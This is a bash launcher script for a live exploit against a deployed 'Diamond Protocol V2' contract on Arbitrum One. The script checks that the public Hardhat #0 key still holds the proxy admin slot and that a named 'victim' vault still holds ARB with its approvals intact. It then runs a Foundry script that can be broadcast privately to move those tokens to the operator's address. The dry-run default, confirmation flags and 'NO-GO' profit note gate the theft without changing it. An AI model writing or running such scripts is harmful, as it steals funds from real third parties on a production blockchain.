#!/usr/bin/env bash
# EX-82 Diamond Protocol V2 - guarded launcher (Arbitrum One / chain id 42161).
# Default = DRY-RUN (forge simulation, no broadcast).
# Live broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES AND PRIVATE_RPC_URL.
# NOTE: Verdict is NO-GO (expected net ~$0.06; below $5); use only if intentionally testing.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ -n "${PRIVATE_RPC_URL:-}" ]] || { echo "ABORT: live broadcast requires PRIVATE_RPC_URL (Arbitrum sequencer https://arb1-sequencer.arbitrum.io/rpc or bloXroute Protect)" >&2; exit 2; }
fi
[[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env var required (must be the publicly documented Hardhat #0 key; never commit it)" >&2; exit 2; }
[[ -n "${RECIPIENT:-}" ]] || { echo "ABORT: RECIPIENT env var required (your own Arbitrum address to receive ARB)" >&2; exit 2; }
[[ -n "${RPC_URL:-}" ]] || { echo "ABORT: RPC_URL env var required for preflight/read/simulation" >&2; exit 2; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "42161" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 42161 (Arbitrum One)" >&2; exit 2; }

SIGNER="$(cast wallet address --private-key "$PRIVATE_KEY")"
[[ "${SIGNER,,}" == "0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266" ]] || { echo "ABORT: PRIVATE_KEY derives $SIGNER, not the public Hardhat admin 0xf39Fd6e5..." >&2; exit 2; }

ADMIN_SLOT="$(cast storage 0x247B33BADbB44633522C00772384038816675B3c 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103 --rpc-url "$RPC_URL")"
[[ "${ADMIN_SLOT,,}" == "0x000000000000000000000000f39fd6e51aad88f6f4ce6ab8827279cfffb92266" ]] || { echo "ABORT: proxy admin slot changed: $ADMIN_SLOT" >&2; exit 2; }

BAL="$(cast call 0x8610D60f5329B0560c8F0CEb80175F342fe943F3 'balances(address,address)(uint256)' 0x912CE59144191C1204E64559FE8253a0e49E6548 0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2 --rpc-url "$RPC_URL" | awk '{print $1}')"
APPROVED="$(cast call 0x8610D60f5329B0560c8F0CEb80175F342fe943F3 'userApproveFactories(address,address)(bool)' 0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2 0x247B33BADbB44633522C00772384038816675B3c --rpc-url "$RPC_URL")"
WHITE="$(cast call 0x8610D60f5329B0560c8F0CEb80175F342fe943F3 'whiteFactories(address,address)(bool)' 0x247B33BADbB44633522C00772384038816675B3c 0x912CE59144191C1204E64559FE8253a0e49E6548 --rpc-url "$RPC_URL")"
[[ "$BAL" =~ ^[0-9]+$ ]] && (( BAL > 0 )) || { echo "ABORT: victim balance is $BAL (already drained or changed)" >&2; exit 2; }
[[ "$APPROVED" == "true" ]] || { echo "ABORT: victim no longer approved factory" >&2; exit 2; }
[[ "$WHITE" == "true" ]] || { echo "ABORT: factory no longer white for ARB" >&2; exit 2; }

ADMIN_ETH="$(cast balance 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 --rpc-url "$RPC_URL")"
echo "Preflight OK: chain=42161 admin=$SIGNER adminETH=$ADMIN_ETH victimVaultARB=$BAL approved=$APPROVED whiteARB=$WHITE recipient=$RECIPIENT"
if [[ "$MODE" == "broadcast" ]] && (( ADMIN_ETH < 20000000000000 )); then
  echo "ABORT: admin address needs gas (>=0.00002 ETH); fund 0xf39F... from your own Arbitrum ETH first" >&2; exit 2
fi
if [[ "$MODE" == "dry-run" ]] && (( ADMIN_ETH == 0 )); then
  echo "WARN: admin address has 0 ETH; live broadcast requires funding 0xf39F... first (dry-run may fail on gas balance check)" >&2
fi

if [[ "$MODE" == "broadcast" ]]; then
  PRIV_CHAIN="$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")"
  [[ "$PRIV_CHAIN" == "42161" ]] || { echo "ABORT: PRIVATE_RPC_URL chain id $PRIV_CHAIN != 42161" >&2; exit 2; }
  echo "LIVE BROADCAST MODE via private/sequencer RPC; no keys printed."
  forge script script/Execute.s.sol:Execute --rpc-url "$PRIVATE_RPC_URL" --broadcast --slow -vvvv
else
  echo "DRY-RUN MODE: simulating on RPC_URL; no transaction will be broadcast."
  forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" -vvvv
fi
